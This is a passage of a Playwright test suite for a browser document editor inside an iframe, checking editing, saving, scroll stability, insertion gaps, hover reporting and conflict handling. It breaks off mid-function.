    const before = { heading: await topOf(heading), field: await topOf(editor(page)), height: (await fieldText(page).boundingBox())!.height };

    await page.keyboard.press('End');
    await page.keyboard.type(' It only forwards ciphertext.');
    await page.keyboard.press('Enter');
    await page.keyboard.type('And never reads a frame.');
    const typed = `${PARAGRAPH} It only forwards ciphertext.\nAnd never reads a frame.`;
    await expect.poll(async () => (await reported(page)).drafts.at(-1)).toBe(typed);
    // Not a draft a key.
    expect((await reported(page)).drafts.length).toBeLessThan(5);
    expect((await fieldText(page).boundingBox())!.height).toBeGreaterThan(before.height);
    expect(await topOf(editor(page))).toBe(before.field);
    expect(await topOf(heading)).toBe(before.heading);

    await page.keyboard.press('Control+Enter');
    await expect.poll(async () => (await reported(page)).sent).toEqual([typed]);
    expect((await reported(page)).fieldActions).toEqual([`save ${typed}`]);
    await expect(editor(page).getByRole('button', { name: /^Saving…/ })).toBeDisabled();
    await expect(editor(page).getByRole('button', { name: 'Cancel' })).toBeDisabled();
    await expect(fieldText(page)).not.toBeEditable();

    await page.evaluate(() => window.docFrame.refuse('the doc is over its size limit.'));
    await expect(editor(page).getByRole('alert')).toHaveText('Not saved: the doc is over its size limit.');
    await expectField(fieldText(page), typed);
    await expect(fieldText(page)).toBeEditable();
    await page.keyboard.press('Backspace');
    await expect.poll(() => page.evaluate(() => window.docFrame.editor())).toBe('editing');
    await expect(editor(page).getByRole('alert')).toBeHidden();
    await editor(page).getByRole('button', { name: /^Save/ }).click();
    await expect.poll(async () => (await reported(page)).sent).toEqual([typed, typed.slice(0, -1)]);
  });

  test('typing doesn’t scroll the page while the line typed on shows, though the strip doesn’t', async ({ page }) => {
    const body = `${Array.from({ length: 40 }, (_, i) => `Paragraph ${i + 1}: ${'words that fill a few lines of the doc '.repeat(8)}`).join('\n\n')}\n`;
    await editable(page, body);
    await open(page, body, 'Paragraph 20:');
    const strip = async () => (await editor(page).locator('.doc-editor-strip').boundingBox())!.y;
    const { height } = page.viewportSize()!;
    // The caret is on the last line, above the strip.
    await page.evaluate((by) => window.scrollBy(0, by), (await strip()) - height);
    await expect.poll(async () => Math.abs((await strip()) - height)).toBeLessThanOrEqual(1);
    await settled(page);
    const scrolled = await page.evaluate(() => window.scrollY);

    await page.keyboard.type('x');
    await expectField(fieldText(page), /x$/);
    await settled(page);
    expect(await page.evaluate(() => window.scrollY)).toBe(scrolled);
  });

  test('a version arriving while the owner edits lays the field out again with their text, caret and focus, its top where it was', async ({ page }) => {
    const paragraphs = Array.from({ length: 40 }, (_, i) => `Paragraph ${i + 1}: ${'words that fill a few lines of the doc '.repeat(4)}`);
    const body = `${paragraphs.join('\n\n')}\n`;
    await editable(page, body);
    await open(page, body, 'Paragraph 20:');
    await page.evaluate(async (y) => window.scrollBy(0, y - 200), (await page.locator('iframe.doc-frame').boundingBox())!.y + (await topOf(editor(page))));
    const onScreen = async () => (await editor(page).boundingBox())!.y;
    const before = { field: await onScreen(), scrolled: await page.evaluate(() => window.scrollY) };

    await page.keyboard.press('End');
    await page.keyboard.type(' typed');
    for (let i = 0; i < 3; i++) await page.keyboard.press('ArrowLeft');
    // Before the draft is reported, maybe: the field keeps what was typed, and the page gets it.
    const added = body.replace('Paragraph 3:', `Added: ${'a paragraph the agent added, a few lines long '.repeat(6)}\n\nParagraph 3:`);
    await page.evaluate((s) => window.docFrame.version(s), added);
    await expect(page.frameLocator('iframe.doc-frame').locator('p', { hasText: 'Added:' })).toBeVisible();

    const typed = `${paragraphs[19]} typed`;
    await expectField(fieldText(page), typed);
    await expect(fieldText(page)).toBeFocused();
    await expect.poll(async () => Math.abs((await onScreen()) - before.field)).toBeLessThanOrEqual(2);
    expect(await page.evaluate(() => window.scrollY)).toBeGreaterThan(before.scrolled);
    await expect.poll(async () => (await reported(page)).drafts.at(-1)).toBe(typed);
    await page.keyboard.type('X');
    await expectField(fieldText(page), `${paragraphs[19]} tyXped`);
  });

  test('away from the field, what the owner reads holds the place: a version arriving keeps it where it was', async ({ page }) => {
    const paragraphs = Array.from({ length: 40 }, (_, i) => `Paragraph ${i + 1}: ${'words that fill a few lines of the doc '.repeat(4)}`);
    const body = `${paragraphs.join('\n\n')}\n`;
    const { f } = await editable(page, body);
    await open(page, body, 'Paragraph 2:');
    const read = page.frameLocator('iframe.doc-frame').locator('p', { hasText: 'Paragraph 30:' });
    await f.evaluate(() => {
      const w = globalThis as { viewTop?: number };
      addEventListener('message', (e) => e.data?.kind === 'view' && (w.viewTop = e.data.top));
    });
    await page.evaluate((y) => window.scrollBy(0, y - 100), (await read.boundingBox())!.y);
    const frameTop = () => page.locator('iframe.doc-frame').evaluate((e) => e.getBoundingClientRect().top);
    await expect.poll(async () => (await f.evaluate(() => (globalThis as { viewTop?: number }).viewTop)) === -(await frameTop())).toBe(true);
    const before = (await read.boundingBox())!.y;

    await page.evaluate((s) => window.docFrame.version(s), body.replace('Paragraph 10:', `Added: ${'a paragraph the agent added, a few lines long '.repeat(6)}\n\nParagraph 10:`));
    await expect(page.frameLocator('iframe.doc-frame').locator('p', { hasText: 'Added:' })).toBeVisible();
    await expect.poll(async () => Math.abs((await read.boundingBox())!.y - before)).toBeLessThanOrEqual(2);
    await expectField(fieldText(page), paragraphs[1]);
  });

  test('away from the field, what the owner reads holds the place as the field closes', async ({ page }) => {
    // Long enough that the window isn't scrolled to the doc's end, which would hide a move.
    const paragraphs = Array.from({ length: 90 }, (_, i) => `Paragraph ${i + 1}: ${'words that fill a few lines of the doc '.repeat(4)}`);
    const body = `${paragraphs.join('\n\n')}\n`;
    const { f } = await editable(page, body);
    await open(page, body, 'Paragraph 2:');
    for (let i = 0; i < 6; i++) await page.keyboard.press('Enter');
    const read = page.frameLocator('iframe.doc-frame').locator('p', { hasText: 'Paragraph 30:' });
    await f.evaluate(() => {
      const w = globalThis as { viewTop?: number };
      addEventListener('message', (e) => e.data?.kind === 'view' && (w.viewTop = e.data.top));
    });
    await page.evaluate((y) => window.scrollBy(0, y - 100), (await read.boundingBox())!.y);
    const frameTop = () => page.locator('iframe.doc-frame').evaluate((e) => e.getBoundingClientRect().top);
    await expect.poll(async () => (await f.evaluate(() => (globalThis as { viewTop?: number }).viewTop)) === -(await frameTop())).toBe(true);
    const before = (await read.boundingBox())!.y;

    await page.keyboard.press('Escape');
    await expect(editor(page)).toHaveCount(0);
    await expect.poll(async () => Math.abs((await read.boundingBox())!.y - before)).toBeLessThanOrEqual(2);
  });

  test('a block opened in place of a field open above it opens where the owner saw it', async ({ page }) => {
    // Long enough that the window has room to scroll both ways.
    const body = `${Array.from({ length: 90 }, (_, i) => `Paragraph ${i + 1}: words of the doc.`).join('\n\n')}\n`;
    const { doc } = await editable(page, body);
    await open(page, body, 'Paragraph 40:');
    const block = doc.locator('p', { hasText: 'Paragraph 42:' });
    await page.evaluate((y) => window.scrollBy(0, y - 300), (await block.boundingBox())!.y);
    await settled(page);
    const before = (await block.boundingBox())!.y;

    await open(page, body, 'Paragraph 42:');
    await expectField(fieldText(page), 'Paragraph 42: words of the doc.');
    await settled(page);
    expect(Math.abs((await editor(page).boundingBox())!.y - before)).toBeLessThanOrEqual(1);
  });

  test('the strip shows the save under way, or its refusal, when the field is laid out anew in another view and back', async ({ page }) => {
    await editable(page, SOURCE);
    await open(page, SOURCE, PARAGRAPH);
    await page.keyboard.press('End');
    await page.keyboard.type('!');
    await page.keyboard.press('Control+Enter');
    await expect(fieldText(page)).not.toBeEditable();
    for (const view of ['source', 'rendered'] as const) {
      await page.evaluate((v) => window.docFrame.view(v), view);
      await expectField(fieldText(page), `${PARAGRAPH}!`);
      await expect(fieldText(page)).not.toBeEditable();
      await expect(editor(page).getByRole('button', { name: /^Saving…/ })).toBeDisabled();
    }

    await page.evaluate(() => window.docFrame.refuse('nope.'));
    await expect(editor(page).getByRole('alert')).toHaveText('Not saved: nope.');
    for (const view of ['source', 'rendered'] as const) {
      await page.evaluate((v) => window.docFrame.view(v), view);
      await expect(fieldText(page)).toBeEditable();
      await expect(editor(page).getByRole('alert')).toHaveText('Not saved: nope.');
    }
  });

  test('in the field, the frame’s own keys and clicks do nothing: steps, the comment shortcut, Escape, doc clicks and selection reports', async ({ page }) => {
    await editable(page, SOURCE);
    await open(page, SOURCE, PARAGRAPH);
    const r0 = await reported(page);

    await page.keyboard.press('End');
    for (const key of ['j', 'k', 'n', 'Shift+N']) await page.keyboard.press(key);
    await expectField(fieldText(page), `${PARAGRAPH}jknN`);
    await page.keyboard.press('Shift+Home');
    await page.keyboard.press('Control+Alt+KeyM');
    await fieldText(page).click({ position: { x: 20, y: 10 } });
    await page.keyboard.press('Escape');
    await expect.poll(async () => (await reported(page)).fieldActions).toEqual(['escape']);
    await expect(editor(page)).toHaveCount(0);

    const r = await reported(page);
    expect(r.steps).toEqual([]);
    expect(r.comments).toEqual([]);
    expect(r.escapes).toBe(0);
    expect(r.docClicks).toBe(r0.docClicks);
    expect(r.selections.slice(r0.selections.length).filter((s) => s !== null)).toEqual([]);
  });

  test.describe('the gaps between blocks, for the page’s "+"', () => {
    const LAST = 'Each instance registers with its id.';
    const gaps = (page: Page) => page.frameLocator('iframe.doc-frame').locator('.add-here');
    const last = async (page: Page) => (await reported(page)).hovers.at(-1);
    // What was last reported under the mouse: the offset of a gap or of a block.
    const under = async (page: Page) => {
      const h = await last(page);
      return h?.gap ? { gap: h.gap.offset } : h?.block ? { block: h.block.offset } : null;
    };
    // Moves the mouse to the frame's point x, y.
    async function hover(page: Page, x: number, y: number) {
      const box = (await page.locator('iframe.doc-frame').boundingBox())!;
      await page.mouse.move(box.x + x, box.y + y);
    }
    // The frame's top and bottom of what shows of a locator.
    const edges = (l: Locator) => l.evaluate((e) => ({ top: e.getBoundingClientRect().top, bottom: e.getBoundingClientRect().bottom, left: e.getBoundingClientRect().left }));

    test('the one under the mouse is reported in place of a block, and Add here opens an empty field there', async ({ page }) => {
      const { doc } = await editable(page, SOURCE);
      const heading = doc.locator('h1');
      const paragraph = doc.locator('p', { hasText: 'forwards frames' });
      // Before the heading, between each two of the five blocks, and after the last.
      await expect(gaps(page)).toHaveCount(6);
      const before = { heading: await edges(heading), paragraph: await edges(paragraph) };
      const overText = () => hover(page, before.paragraph.left + 40, (before.paragraph.top + before.paragraph.bottom) / 2);
      const middle = (before.heading.bottom + before.paragraph.top) / 2;
      const at = SOURCE.indexOf(PARAGRAPH);
      await overText();
      await expect.poll(() => under(page)).toEqual({ block: at });
      await hover(page, before.paragraph.left + 40, middle);
      await expect.poll(() => last(page)).toMatchObject({ block: null, gap: { offset: at }, focused: null, moved: 'mouse' });
      expect((await last(page))!.gap!.middle).toBeCloseTo(middle, 1);
      await overText();
      await expect.poll(() => under(page)).toEqual({ block: at });

      // A click in the gap is the doc's.
      const docClicks = (await reported(page)).docClicks;
      await page.mouse.click((await page.locator('iframe.doc-frame').boundingBox())!.x + before.paragraph.left + 2, (await page.locator('iframe.doc-frame').boundingBox())!.y + middle);
      await expect.poll(async () => (await reported(page)).docClicks).toBe(docClicks + 1);
      expect((await reported(page)).adds).toEqual([]);

      const button = gaps(page).nth(1).getByRole('button', { name: 'Add here' });
      await button.press('Enter');
      expect((await reported(page)).adds).toEqual([at]);
      await expect(doc.getByRole('textbox', { name: 'New text, Markdown source' })).toBeFocused();
      await expectField(fieldText(page), '');
      await expect(editor(page).locator('.doc-editor-kind')).toHaveText('New text · Markdown');
      const field = await edges(editor(page));
      expect(field.top).toBeGreaterThanOrEqual(before.heading.bottom);
      expect((await edges(paragraph)).top).toBeGreaterThan(field.bottom);
      // The gap the field is in is none; the others stay.
      await expect(gaps(page)).toHaveCount(6);
      await expect(gaps(page).nth(1)).toBeHidden();
      const [paragraphNow, next] = [await edges(paragraph), await edges(doc.locator('h2'))];
      await hover(page, before.paragraph.left + 40, (paragraphNow.bottom + next.top) / 2);
      await expect.poll(() => under(page)).toEqual({ gap: SOURCE.indexOf('## Instances') });
      for (const y of [(field.top + field.bottom) / 2, field.top - 2, field.bottom + 2]) {
        await hover(page, before.paragraph.left + 40, y);
        await expect.poll(() => under(page)).toBeNull();
      }

      await page.keyboard.type('New.');
      await page.keyboard.press('Control+Enter');
      await expect.poll(async () => (await reported(page)).sent).toEqual(['\n\nNew.']);
    });

    test('before the first block and after the last, Add here adds there', async ({ page }) => {
      await editable(page, SOURCE);
      await gaps(page).nth(0).getByRole('button').press('Enter');
      await expect(fieldText(page)).toBeFocused();
      await editor(page).getByRole('button', { name: 'Cancel' }).click();
      await gaps(page).nth(5).getByRole('button').press('Enter');
      expect((await reported(page)).adds).toEqual([0, SOURCE.indexOf(LAST) + LAST.length]);
    });

    test('one takes at most the 8px of a block nearest it, and a thinner block keeps the 8px around its middle', async ({ page }) => {
      const source = 'First.\n\n***\n\nLast.\n';
      const { doc } = await editable(page, source);
      const check = async (points: [number, object][]) => {
        for (const [y, what] of points) {
          await hover(page, 60, y);
          await expect.poll(() => under(page), `at ${y}`).toEqual(what);
        }
      };
      const [first, rule, end] = [await edges(doc.locator('p').first()), await edges(doc.locator('hr')), await edges(doc.locator('p').last())];
      const [ruleAt, lastAt] = [source.indexOf('***'), source.indexOf('Last.')];
      const middle = (rule.top + rule.bottom) / 2;
      expect(rule.bottom - rule.top).toBeLessThan(8);
      await check([
        [first.top + 2, { gap: 0 }],
        [first.top + 9, { block: 0 }],
        [first.bottom - 1, { block: 0 }],
        [middle - 6, { gap: ruleAt }],
        [middle - 3, { block: ruleAt }],
        [middle + 3, { block: ruleAt }],
        [middle + 6, { gap: lastAt }],
        [end.bottom - 9, { block: lastAt }],
        [end.bottom + 3, { gap: source.trimEnd().length }],
      ]);
      // As tall as the stretch that is its own, for the mouse to cross level with it.
      await hover(page, 60, middle + 2);
      await expect.poll(async () => (await last(page))?.block?.rect.height).toBe(8);

      // Two lines of the source with no room between them.
      const tight = '# Relay\nRight under it.\n';
      await page.evaluate((s) => window.docFrame.show(s, [], [], 'source'), tight);
      await page.evaluate(() => window.docFrame.edits(true));
      await expect(gaps(page)).toHaveCount(3);
      const edge = await edges(doc.locator('.source-line').nth(1));
      const under2 = tight.indexOf('Right');
      await check([
        [edge.top - 9, { block: 0 }],
        [edge.top - 4, { gap: under2 }],
        [edge.top + 4, { gap: under2 }],
        [edge.top + 9, { block: under2 }],
      ]);
    });

    test('there is none above the frontmatter, in either view: the first is right after it', async ({ page }) => {
      const source = '---\ntitle: Sessions\n---\n\n# Doc\n';
      const { doc } = await editable(page, source);
      for (const view of ['rendered', 'source'] as const) {
        if (view === 'source') await sourceView(page);
        await expect(gaps(page)).toHaveCount(3);
        await expect(gaps(page).nth(0)).toHaveCSS('display', 'none');
        // The properties are drawn under the title.
        const title = await edges(view === 'source' ? doc.locator('.source-line').last() : doc.locator('h1'));
        await hover(page, title.left + 40, (title.top + title.bottom) / 2);
        await expect.poll(() => under(page)).toEqual({ block: source.indexOf('# Doc') });
        const card = await edges(view === 'source' ? doc.locator('.source-line').first() : doc.locator('.frontmatter'));
        await hover(page, card.left + 40, view === 'source' ? card.top + 2 : card.top - 4);
        await settled(page);
        expect(await under(page)).toEqual({ block: view === 'source' ? 0 : source.indexOf('# Doc') });
      }
      await gaps(page).nth(1).getByRole('button').press('Enter');
      await expect(fieldText(page)).toBeFocused();
      await page.keyboard.type('New.');
      await page.keyboard.press('Control+Enter');
      await expect.poll(async () => (await reported(page)).sent).toEqual(['\n\nNew.']);
    });

    test('each is a Tab stop in the doc’s order, reported apart from what is under the mouse, with which of the two moved', async ({ page }) => {
      const { doc } = await editable(page, SOURCE);
      const at = SOURCE.indexOf(PARAGRAPH);
      const text = await edges(doc.locator('p', { hasText: 'forwards frames' }));
      await hover(page, text.left + 40, (text.top + text.bottom) / 2);
      await expect.poll(() => under(page)).toEqual({ block: at });
      await gaps(page).nth(0).getByRole('button').focus();
      await expect.poll(() => last(page)).toMatchObject({ block: { offset: at }, focused: { offset: 0 }, moved: 'focus' });
      await page.keyboard.press('Tab');
      await expect.poll(() => last(page)).toMatchObject({ block: { offset: at }, focused: { offset: at }, moved: 'focus' });
      // Within the block it was over already.
      await hover(page, text.left + 50, (text.top + text.bottom) / 2);
      await expect.poll(() => last(page)).toMatchObject({ block: { offset: at }, focused: { offset: at }, moved: 'mouse' });
      await page.keyboard.press('Enter');
      expect((await reported(page)).adds).toEqual([at]);
      await expect(fieldText(page)).toBeFocused();
      await expect.poll(async () => (await last(page))?.focused).toBeNull();
    });

    test('is under a passage Show changes shows as removed between two blocks, not across it', async ({ page }) => {
      await loadBundle(page, code);
      const at = SOURCE.indexOf(PARAGRAPH);
      const doc = await show(page, SOURCE, [], [{ id: 'c1', start: at, end: at, removed: 'Gone, a removed paragraph.\n\n' }]);
      await page.evaluate(() => window.docFrame.edits(true));
      await frame(page);
      const removed = await edges(doc.locator('.shit-removed'));
      const paragraph = await edges(doc.locator('p', { hasText: 'forwards frames' }));
      await hover(page, removed.left + 40, (removed.top + removed.bottom) / 2);
      await settled(page);
      expect(await under(page)).toBeNull();
      await hover(page, paragraph.left + 40, (removed.bottom + paragraph.top) / 2);
      await expect.poll(() => under(page)).toEqual({ gap: at });
      expect((await last(page))!.gap!.middle).toBeCloseTo((removed.bottom + paragraph.top) / 2, 1);
    });

    test('there is none while the doc takes no edits, and their buttons draw nothing over it when it does', async ({ page }) => {
      await loadBundle(page, code);
      const doc = await show(page, SOURCE);
      await frame(page);
      await expect(doc.locator('h1')).toBeVisible();
      await expect(gaps(page)).toHaveCount(0);
      await page.mouse.move(0, 0);
      const article = page.frameLocator('iframe.doc-frame').locator('#doc');
      const bare = await article.screenshot();
      await page.evaluate(() => window.docFrame.edits(true));
      await expect(gaps(page)).toHaveCount(6);
      expect((await article.screenshot()).equals(bare)).toBe(true);
      await page.evaluate(() => window.docFrame.edits(false));
      await expect(gaps(page)).toHaveCount(0);
    });
  });

  test.describe('the block under the mouse, for the page’s pencil', () => {
    const LIST = '# Relay\n\nThe relay forwards frames between instances and browsers.\n\n- one\n- two\n  - nested\n\n  - loose\n\n```\ncode\n```\n\n> quoted\n\nLast.[^1]\n\n[^1]: A footnote.\n';
    const boxOf = (l: Locator) =>
      l.evaluate((e) => {
        const { top, left, width, height } = e.getBoundingClientRect();
        return { top, left, width, height };
      });
    // The block last reported, with the source it is in.
    const last = async (page: Page) => blockOf((await reported(page)).hovers.at(-1));
    async function move(page: Page, x: number, y: number) {
      const box = (await page.locator('iframe.doc-frame').boundingBox())!;
      await page.mouse.move(box.x + x, box.y + y);
    }
    // Over the middle of what shows of l's first line.
    async function over(page: Page, l: Locator) {
      const b = await boxOf(l);
      await move(page, b.left + 4, b.top + 10);
    }

    test('is reported with its box and an offset in it: a top-level block whole, a list’s innermost item, a footnote', async ({ page }) => {
      const { doc } = await editable(page, LIST);
      const cases: [Locator, string][] = [
        [doc.locator('h1'), '# Relay'],
        [doc.locator('p', { hasText: 'forwards frames' }), 'The relay forwards'],
        [doc.locator('#doc > ul > li').first(), 'one'],
        [doc.locator('#doc > ul > li').last(), 'two'],
        [doc.locator('li li').first(), 'nested'],
        [doc.locator('#doc > pre'), '```\ncode'],
        [doc.locator('blockquote'), '> quoted'],
        [doc.locator('.footnotes li'), 'A footnote.'],
      ];
      for (const [block, text] of cases) {
        await over(page, block);
        await expect.poll(() => last(page)).toEqual({ offset: LIST.indexOf(text), rect: await asReported(page, await boxOf(block)), source: LIST });
      }
    });

    test('is none in the gaps between blocks, which a list’s items have none between, is the one level with the mouse beside the text, and none once the mouse leaves', async ({ page }) => {
      const { doc } = await editable(page, LIST);
      const box = (await page.locator('iframe.doc-frame').boundingBox())!;
      const paragraph = await boxOf(doc.locator('p', { hasText: 'forwards frames' }));
      await over(page, doc.locator('p', { hasText: 'forwards frames' }));
      await expect.poll(() => last(page)).toEqual({ offset: LIST.indexOf('The relay'), rect: await asReported(page, paragraph), source: LIST });
      await move(page, 40, paragraph.top + paragraph.height + 4);
      await expect.poll(() => last(page)).toBeNull();
      // In the list's indent, left of its items.
      const item = await boxOf(doc.locator('#doc > ul > li').first());
      await move(page, 2, item.top + 10);
      await expect.poll(() => last(page)).toMatchObject({ offset: LIST.indexOf('one') });
      const [nested, loose] = [await boxOf(doc.locator('li li').first()), await boxOf(doc.locator('li li').last())];
      await over(page, doc.locator('li li').first());
      await expect.poll(() => last(page)).toMatchObject({ offset: LIST.indexOf('nested') });
      expect(loose.top - nested.top - nested.height).toBeGreaterThan(8);
      await move(page, 60, (nested.top + nested.height + loose.top) / 2);
      await settled(page);
      // The item they are nested in.
      expect((await reported(page)).hovers.at(-1)).toMatchObject({ block: { offset: LIST.indexOf('two') }, gap: null });

      await page.mouse.move(box.x + 40, box.y + box.height + 20);
      await expect.poll(() => last(page)).toBeNull();
      // Again to where the page had the mouse last, and a version doesn't bring back the block it left.
      await over(page, doc.locator('h1'));
      await expect.poll(() => last(page)).toMatchObject({ offset: 0 });
      await page.mouse.move(box.x + 40, box.y + box.height + 20);
      await expect.poll(() => last(page)).toBeNull();
      const longer = LIST.replace('Last.', 'Last, longer.');
      await page.evaluate((s) => window.docFrame.version(s), longer);
      await expect(doc.locator('p', { hasText: 'Last, longer.' })).toBeVisible();
      expect(await last(page)).toBeNull();
    });

    test('is reported again as a version moves it, and not over the field open or where the doc takes no edits', async ({ page }) => {
      const { doc } = await editable(page, LIST);
      const heading = doc.locator('h1');
      await over(page, heading);
      await expect.poll(() => last(page)).toMatchObject({ offset: 0, source: LIST });
      const longer = LIST.replace('# Relay', '# Relay, its frames and its instances');
      await page.evaluate((s) => window.docFrame.version(s), longer);
      await expect.poll(() => last(page)).toEqual({ offset: 0, rect: await asReported(page, await boxOf(heading)), source: longer });

      await open(page, longer, 'Last.');
      await over(page, editor(page));
      await expect.poll(() => last(page)).toBeNull();
      await over(page, heading);
      await expect.poll(() => last(page)).toMatchObject({ offset: 0 });
      await editor(page).getByRole('button', { name: 'Cancel' }).click();
      await over(page, heading);
      await expect.poll(() => last(page)).toMatchObject({ offset: 0 });
      await page.evaluate(() => window.docFrame.edits(false));
      await expect.poll(() => last(page)).toBeNull();
      await page.evaluate(() => window.docFrame.edits(true));
      await expect.poll(() => last(page)).toMatchObject({ offset: 0 });
    });
  });

  test('E in the doc gives the page the offset of the caret, in its block at the end of its text too, or of the selection', async ({ page }) => {
    const { f } = await editable(page, SOURCE);
    const editKeys = async () => (await reported(page)).editKeys;
    await page.locator('iframe.doc-frame').focus();
    const caret = (selector: string, from: number, to?: [string, number]) =>
      f.evaluate(
        ([s, at, end]) => {
          const text = (q: string) => document.querySelector(q)!.firstChild!;
          const node = text(s);
          const offset = at < 0 ? node.textContent!.length : at;
          const [focus, focusAt] = end ? [text(end[0]), end[1]] : [node, offset];
          document.getSelection()!.setBaseAndExtent(node, offset, focus, focusAt);
        },
        [selector, from, to] as const,
      );
    // With nothing selected yet, nothing.
    await page.keyboard.press('e');
    await caret('#doc > p', 4);
    await page.keyboard.press('e');
    await expect.poll(editKeys).toEqual([SOURCE.indexOf('relay forwards')]);
    await caret('#doc > p', -1);
    await page.keyboard.press('e');
    await expect.poll(async () => (await editKeys()).at(-1)).toBe(SOURCE.indexOf(PARAGRAPH) + PARAGRAPH.length - 1);
    // From the end of the paragraph into the heading after it, whose text is what's selected.
    await caret('#doc > p', -1, ['h2', 4]);
    await page.keyboard.press('e');
    await expect.poll(async () => (await editKeys()).at(-1)).toBe(SOURCE.indexOf('## Instances'));
    await page.keyboard.press('Control+e');
    await page.evaluate(() => window.docFrame.edits(false));
    // The frame has taken it once the gaps' buttons go.
    await expect(page.frameLocator('iframe.doc-frame').locator('.add-here')).toHaveCount(0);
    await page.keyboard.press('e');
    // Keys are taken in order: a step after them says they were.
    await page.keyboard.press('j');
    await expect.poll(async () => (await reported(page)).steps).toEqual(['next']);
    expect(await editKeys()).toHaveLength(3);
  });

  test('a conflict to settle by hand shows the passage now above the owner’s text, its changes marked as text, with Take theirs and Keep mine in Cancel’s place', async ({
    page,
  }) => {
    await editable(page, SOURCE);
    await open(page, SOURCE, PARAGRAPH);
    // What the owner saved, which the field keeps through the refusal.
    await typeInField(fieldText(page), 'Mine.');
    const now = [{ text: 'The relay ' }, { text: 'forwards', mark: 'removed' as const }, { text: 'relays', mark: 'added' as const }, { text: ' frames <b>as is</b>.' }];
    await page.evaluate(([now, reason]) => window.docFrame.conflict({ version: 3, now, mine: 'Mine.' }, reason), [now, 'this passage changed.'] as const);

    const panel = editor(page).getByLabel('The passage now, v3, with the changes since you started');
    await expect(panel).toHaveText('Now · v3, since you startedThe relay forwardsrelays frames <b>as is</b>.');
    await expect(panel.locator('del')).toHaveText('forwards');
    await expect(panel.locator('ins')).toHaveText('relays');
    await expect(panel.locator('b')).toHaveCount(0);
    expect((await panel.boundingBox())!.y).toBeLessThan((await fieldText(page).boundingBox())!.y);
    await expectField(fieldText(page), 'Mine.');
    await expect(editor(page).getByRole('alert')).toHaveText('Not saved: this passage changed.');
    await expect(editor(page).getByRole('button')).toHaveText(['Preview', 'Take theirs', 'Keep mine', 'SaveCtrl+↵']);

    await editor(page).getByRole('button', { name: 'Keep mine' }).click();
    await editor(page).getByRole('button', { name: 'Take theirs' }).click();
    await expect.poll(async () => (await reported(page)).fieldActions).toEqual(['keep mine', 'take theirs']);
  });

  test('a field whose block a version removed stays where the block was with the owner’s text, saying so, with Cancel and Save as new text', async ({ page }) => {
    const { doc } = await editable(page, SOURCE);
    await open(page, SOURCE, PARAGRAPH);
    await typeInField(fieldText(page), 'Mine.');
    await expect.poll(async () => (await reported(page)).drafts).toContain('Mine.');
    await page.evaluate((s) => window.docFrame.version(s), SOURCE.replace(`${PARAGRAPH}\n\n`, ''));

    await expectField(fieldText(page), 'Mine.');
    await expect(editor(page).getByRole('alert')).toHaveText('This passage was removed.');
    await expect(editor(page).getByRole('button')).toHaveText(['Preview', 'Cancel', 'Save as new textCtrl+↵']);
    expect((await editor(page).boundingBox())!.y).toBeLessThan((await doc.locator('h2').boundingBox())!.y);
    expect((await editor(page).boundingBox())!.y).toBeGreaterThan((await doc.locator('h1').boundingBox())!.y);

    await editor(page).getByRole('button', { name: 'Save as new text' }).click();
    await expect.poll(async () => (await reported(page)).fieldActions).toEqual(['save Mine.']);
  });

  test('a field whose list item a version removed stays between the items it was between', async ({ page }) => {
    // Before the next item, and before a block of the item that held it.
    const list = '- one\n- gone\n- two\n  - nested\n  - last\n\n  More of two.\n- three\n\nEnd.\n';
    const { doc } = await editable(page, list);
    let source = list;
    for (const [item, above, below] of [
      ['- gone', 'one', 'two'],
      ['  - last', 'nested', 'More of two.'],
    ]) {
      await open(page, source, item);
      source = source.replace(`${item}\n`, '');
      await page.evaluate((s) => window.docFrame.version(s), source);
      await expect(editor(page).getByRole('alert')).toHaveText('This passage was removed.');
      const field = (await editor(page).boundingBox())!;
      expect((await doc.getByText(above, { exact: true }).boundingBox())!.y).toBeLessThan(field.y);
      expect((await doc.getByText(below, { exact: true }).boundingBox())!.y).toBeGreaterThanOrEqual(field.y + field.height);
      await editor(page).getByRole('button', { name: 'Cancel' }).click();
      await expect(editor(page)).toHaveCount(0);
    }
  });

  test('a new item added after a list item, as a phone’s Add after does, opens in its list right after it, holding the marker, the caret after it', async ({ page }) => {
    const source = 'Before.\n\n- Alpha.\n- Beta.\n  - Nested.\n- Gamma.\n\nAfter.\n';
    await editable(page, source);
    for (const [item, below, marker] of [
      ['Alpha.', 'Beta.', '- '],
      ['Gamma.', 'After.', '- '],
      ['Nested.', 'Gamma.', '  - '],
    ]) {
      await page.evaluate((offset) => window.docFrame.addAfter(offset), source.indexOf(item));
      await expect(fieldText(page)).toBeFocused();
      await expectField(fieldText(page), marker);
      expect(await fieldSelection(fieldText(page))).toEqual([marker.length, marker.length]);
      const field = (await editor(page).boundingBox())!;
      expect((await textAt(page, item)).y).toBeLessThan(field.y);
      expect((await textAt(page, below)).y).toBeGreaterThan(field.y + field.height);
      if (item === 'Nested.') break;
      await editor(page).getByRole('button', { name: 'Cancel' }).click();
      await expect(editor(page)).toHaveCount(0);
    }
    await page.keyboard.type('New.');
    await editor(page).getByRole('button', { name: /^Save/ }).click();
    await expect.poll(async () => (await reported(page)).sent).toEqual(['\n  - New.']);
  });

  test('a field opened unfocused leaves the focus and the keys where they were', async ({ page }) => {
    await editable(page, SOURCE);
    await page.evaluate((offset) => window.docFrame.open(offset, true), SOURCE.indexOf(PARAGRAPH));
    await expectField(fieldText(page), PARAGRAPH);
    await expect(fieldText(page)).not.toBeFocused();
    expect(await page.evaluate(() => document.activeElement?.tagName)).toBe('BODY');
  });

  test('what was typed last reaches the page as the page is hidden, without waiting for a pause', async ({ page }) => {
    const { f } = await editable(page, SOURCE);
    await open(page, SOURCE, PARAGRAPH);
    await f.evaluate(() => {
      // The wait for a pause in typing never ends.
      window.setTimeout = (() => 0) as unknown as typeof window.setTimeout;
    });
    await typeInField(fieldText(page), 'Last words.', { inPlace: true });
    await f.evaluate(() => {
      Object.defineProperty(document, 'visibilityState', { configurable: true, get: () => 'hidden' });
      document.dispatchEvent(new Event('visibilitychange'));
    });
    await expect.poll(async () => (await reported(page)).drafts).toEqual(['Last words.']);
  });
});

// A phone's keyboard shrinks the window (index.html's interactive-widget), as these do; how Chrome on Android
// opens it over a field in a frame, only a phone shows.
test.describe('editing in the source view', () => {
  const SOURCE = '# Relay\n\nThe relay forwards frames.\nBetween both.\n\n- one\n- two\n\n```\ncode\n\nmore\n```\n\n   Last.\n';
  const rows = (page: Page) => page.frameLocator('iframe.doc-frame').locator('.source-line');
  const boxes = (l: Locator) =>
    l.evaluateAll((es) => {
      const rs = es.map((e) => e.getBoundingClientRect());
      const [top, left] = [Math.min(...rs.map((r) => r.top)), Math.min(...rs.map((r) => r.left))];
